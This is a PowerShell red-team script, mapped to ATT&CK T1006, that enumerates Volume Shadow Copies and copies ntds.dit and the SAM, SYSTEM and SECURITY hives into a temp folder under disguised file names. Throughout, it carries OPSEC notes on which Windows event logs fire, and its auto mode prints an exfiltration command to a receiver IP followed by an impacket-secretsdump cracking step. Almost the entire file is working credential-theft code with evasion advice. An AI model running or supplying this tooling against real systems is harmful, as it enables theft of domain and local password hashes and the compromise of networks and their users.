#Requires -Version 5.1
# ATT&CK: T1006 - Direct Volume Access
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (vssadmin.exe / wmic.exe),
#        Application event log VSS provider activity, Sysmon 11 (file created) for copied files.
#        Accessing ntds.dit via VSS avoids LSASS memory access but file audit events
#        still fire if object access auditing is enabled. Always pair with -Cleanup.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][ValidateSet("list","copy","find","auto")]
    [string]$Mode,
    [string]$ShadowPath = "",
    [string]$SourceFile = "",
    [string]$OutDir     = "C:\Windows\Temp",
    [switch]$Cleanup,
    [string]$OutFile    = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Volume Shadow Copy access for locked file extraction. Uses vssadmin LoLBin.

.DESCRIPTION
    Three modes plus an auto mode:
    - list  : Enumerate all VSS shadow copies on the system
    - find  : List interesting credential files within a given shadow path
    - copy  : Copy a specific file from a shadow path to OutDir
    - auto  : Auto-find the newest shadow on C:\ and copy ntds.dit + SAM + SYSTEM + SECURITY

    VSS access allows reading locked files (ntds.dit, SAM hives) without stopping services.
    Combine with sam_dump.ps1 for full credential extraction: SAM covers local accounts,
    ntds.dit covers all domain account hashes.

.PARAMETER Mode
    list | find | copy | auto

.PARAMETER ShadowPath
    VSS device path: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\
    Required for 'copy' and 'find' modes. Auto-discovered in 'auto' mode.

.PARAMETER SourceFile
    File path relative to the volume root (e.g. Windows\NTDS\ntds.dit).
    Required for 'copy' mode.

.PARAMETER OutDir
    Destination directory for copied files. Default: C:\Windows\Temp.

.PARAMETER Cleanup
    Delete copied files after printing the exfil command.

.EXAMPLE
    # List all shadow copies
    .\vss_shadow.ps1 -Mode list

    # Auto-copy credential files from newest shadow
    .\vss_shadow.ps1 -Mode auto -Cleanup

    # Copy a specific file
    .\vss_shadow.ps1 -Mode copy -ShadowPath "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\" -SourceFile "Windows\NTDS\ntds.dit"

    # Find interesting files in a shadow
    .\vss_shadow.ps1 -Mode find -ShadowPath "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\"

Crack:
    impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
#>

function Write-Out {
    param([string]$Line, [string]$Color = "White")
    Write-Host $Line -ForegroundColor $Color
    if ($OutFile -ne "") { $Line | Out-File -FilePath $OutFile -Append -Encoding utf8 }
}

# Admin check
$principal = [Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Write-Out "[-] Requires administrator privileges." "Red"
    exit 1
}

# ── Parse vssadmin output into objects ────────────────────────────────────────
function Get-ShadowCopies {
    $shadows = @()
    $current = @{}

    $vssOut = & vssadmin list shadows 2>$null
    if ($LASTEXITCODE -ne 0) {
        # Fallback to wmic
        $vssOut = & wmic shadowcopy list full 2>$null
    }

    foreach ($line in $vssOut) {
        $line = $line.Trim()
        # vssadmin format: "Shadow Copy Volume Name: \\?\GLOBALROOT\..."
        if ($line -match 'Shadow Copy Volume Name:\s*(.+)') {
            $current["Path"] = $Matches[1].Trim()
        } elseif ($line -match 'Creation Time:\s*(.+)') {
            $current["Created"] = $Matches[1].Trim()
        } elseif ($line -match 'Originating Volume:\s*(.+)') {
            $current["Volume"] = $Matches[1].Trim()
        } elseif ($line -match 'Shadow Copy ID:\s*(.+)') {
            $current["ID"] = $Matches[1].Trim()
        # wmic format: "DeviceObject = \\?\GLOBALROOT\..."
        } elseif ($line -match 'DeviceObject\s*=\s*(.+)') {
            $current["Path"] = $Matches[1].Trim()
        } elseif ($line -match 'InstallDate\s*=\s*(.+)') {
            $current["Created"] = $Matches[1].Trim()
        } elseif ($line -match 'VolumeName\s*=\s*(.+)') {
            $current["Volume"] = $Matches[1].Trim()
        } elseif ($line -match '^ID\s*=\s*(.+)') {
            $current["ID"] = $Matches[1].Trim()
        } elseif ($line -eq "" -and $current.Count -gt 0) {
            $shadows += [PSCustomObject]$current
            $current = @{}
        }
    }
    if ($current.Count -gt 0) { $shadows += [PSCustomObject]$current }
    return $shadows
}

# ── Target files for auto mode ────────────────────────────────────────────────
$autoTargets = @(
    @{ Rel = "Windows\NTDS\ntds.dit";                  Out = "ntds.dit"   },
    @{ Rel = "Windows\System32\config\SAM";            Out = "svc_sam.hiv" },
    @{ Rel = "Windows\System32\config\SYSTEM";         Out = "svc_sys.hiv" },
    @{ Rel = "Windows\System32\config\SECURITY";       Out = "svc_sec.hiv" }
)

$findTargets = @(
    "Windows\NTDS\ntds.dit",
    "Windows\System32\config\SAM",
    "Windows\System32\config\SYSTEM",
    "Windows\System32\config\SECURITY",
    "Windows\System32\config\RegBack\SAM",
    "Windows\System32\config\RegBack\SYSTEM"
)

# ── Modes ─────────────────────────────────────────────────────────────────────
switch ($Mode) {

    "list" {
        Write-Out "[*] Enumerating VSS shadow copies..." "Cyan"
        $shadows = Get-ShadowCopies

        if ($shadows.Count -eq 0) {
            Write-Out "[-] No shadow copies found (or vssadmin/wmic unavailable)." "Red"
            exit 1
        }

        Write-Out ("{0,-5} {1,-25} {2,-10} {3}" -f "#", "Created", "Volume", "Path") "Cyan"
        Write-Out ("{0,-5} {1,-25} {2,-10} {3}" -f "-", "-------", "------", "----") "Cyan"

        $i = 1
        foreach ($s in $shadows) {
            Write-Out ("{0,-5} {1,-25} {2,-10} {3}" -f $i, $s.Created, $s.Volume, $s.Path) "Green"
            $i++
        }
        Write-Out ""
        Write-Out "[*] Use -Mode auto to extract credentials from the newest shadow." "Yellow"
    }

    "find" {
        if ($ShadowPath -eq "") {
            Write-Out "[-] -ShadowPath required for 'find' mode." "Red"; exit 1
        }
        $ShadowPath = $ShadowPath.TrimEnd('\') + "\"
        Write-Out "[*] Searching for credential files in: $ShadowPath" "Cyan"

        foreach ($rel in $findTargets) {
            $fullPath = $ShadowPath + $rel
            try {
                if (Test-Path $fullPath) {
                    $size = (Get-Item $fullPath).Length
                    Write-Out "[+] Found: $fullPath ($size bytes)" "Green"
                }
            } catch { }
        }
    }

    "copy" {
        if ($ShadowPath -eq "" -or $SourceFile -eq "") {
            Write-Out "[-] -ShadowPath and -SourceFile required for 'copy' mode." "Red"; exit 1
        }
        $ShadowPath = $ShadowPath.TrimEnd('\') + "\"
        $srcFull    = $ShadowPath + $SourceFile.TrimStart('\')
        $outName    = Split-Path $SourceFile -Leaf
        $dstFull    = Join-Path $OutDir $outName

        Write-Out "[*] Copying $srcFull → $dstFull" "Cyan"
        try {
            Copy-Item $srcFull $dstFull -Force
            $size = (Get-Item $dstFull).Length
            Write-Out "[+] Copied: $dstFull ($size bytes)" "Green"
            if ($Cleanup) { Remove-Item $dstFull -Force; Write-Out "[+] Removed: $dstFull" "Green" }
        } catch {
            Write-Out "[-] Copy failed: $($_.Exception.Message)" "Red"
        }
    }

    "auto" {
        Write-Out "[*] Auto mode — finding newest shadow on C:\..." "Cyan"
        $shadows = Get-ShadowCopies | Where-Object { $_.Volume -match "C:" -or $_.Path -match "C" }

        if (-not $shadows -or @($shadows).Count -eq 0) {
            Write-Out "[-] No shadow copies found on C:\." "Red"
            exit 1
        }

        # Pick newest — sort by Created string (vssadmin format is parseable)
        $newest = @($shadows) | Sort-Object Created | Select-Object -Last 1
        $shadowPath = $newest.Path.TrimEnd('\') + "\"

        Write-Out "[+] Using shadow: $shadowPath (created: $($newest.Created))" "Green"
        Write-Out ""

        $copied = @()
        foreach ($t in $autoTargets) {
            $srcFull = $shadowPath + $t.Rel
            $dstFull = Join-Path $OutDir $t.Out

            try {
                if (Test-Path $srcFull) {
                    Copy-Item $srcFull $dstFull -Force
                    $size = (Get-Item $dstFull).Length
                    Write-Out "[+] $($t.Out) ($size bytes)" "Green"
                    $copied += $dstFull
                } else {
                    Write-Out "[-] Not found in shadow: $($t.Rel)" "Yellow"
                }
            } catch {
                Write-Out "[-] Failed: $($t.Rel) — $($_.Exception.Message)" "Red"
            }
        }

        Write-Out ""
        Write-Out "[*] Exfil + crack:" "Yellow"
        Write-Out "    .\certutil_exfil.ps1 -File `"$(Join-Path $OutDir 'ntds.dit')`" -ReceiverIp <ip> -Port <port> -Cleanup" "White"
        Write-Out "    # After transfer:" "White"
        Write-Out "    impacket-secretsdump -ntds ntds.dit -system svc_sys.hiv LOCAL" "White"

        if ($Cleanup) {
            foreach ($p in $copied) {
                Remove-Item $p -Force -ErrorAction SilentlyContinue
                Write-Out "[+] Removed: $p" "Green"
            }
        }
    }
}

Write-Out ""
Write-Out "[*] Done." "Yellow"
